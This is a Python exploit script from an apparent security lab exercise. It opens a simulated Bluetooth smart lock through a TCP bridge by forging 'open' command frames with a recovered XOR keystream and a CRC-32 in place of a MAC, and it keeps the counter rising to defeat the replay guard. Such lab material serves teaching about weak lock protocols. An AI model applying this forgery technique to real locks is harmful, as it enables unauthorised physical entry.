#!/usr/bin/env python3
"""Lab 4 - Task 2 (live): open the lock over the 'BLE over TCP' bridge (port 9101).

The lock is not protected by a MAC, only by a fixed XOR keystream (see
recover_key.py). Knowing the keystream we forge a valid 'open' command for any
challenge on the fly. The challenge/CRC check does not stop us, and the counter
only has to keep growing, so a replay guard built on it is defeated too.

On each connection the lock sends:   NOTIFY 0x<handle> <challenge, 8 hex>
and we answer with:                  WRITE 0x15 <frame, 22 hex>
"""
import socket
import zlib

KEYSTREAM = bytes.fromhex("cbdde7f43002919ae455a5")  # recovered from the capture
OPEN_OP = 0x01
COMMAND_HANDLE = 0x15

# Must stay above any counter the lock has already seen (max in capture: 293).
counter = 60000


def build_frame(challenge: bytes, counter: int) -> bytes:
    body = bytes([OPEN_OP]) + counter.to_bytes(2, "little") + challenge
    body += (zlib.crc32(body) & 0xffffffff).to_bytes(4, "little")  # CRC-32, not a MAC
    return bytes(b ^ k for b, k in zip(body, KEYSTREAM))           # XOR the keystream


def main():
    global counter
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", 9101))
    server.listen()
    print("listening on 9101/tcp")
    while True:
        conn, _ = server.accept()
        with conn:
            line = conn.recv(1024).decode().split()      # NOTIFY 0x.. <challenge>
            if len(line) < 3:
                continue
            challenge = bytes.fromhex(line[2])
            counter += 1                                  # fresh, always-growing counter
            frame = build_frame(challenge, counter)
            conn.sendall(f"WRITE {COMMAND_HANDLE:#06x} {frame.hex()}\n".encode())
            print("challenge", challenge.hex(), "->", conn.recv(1024).decode().strip())


if __name__ == "__main__":
    main()
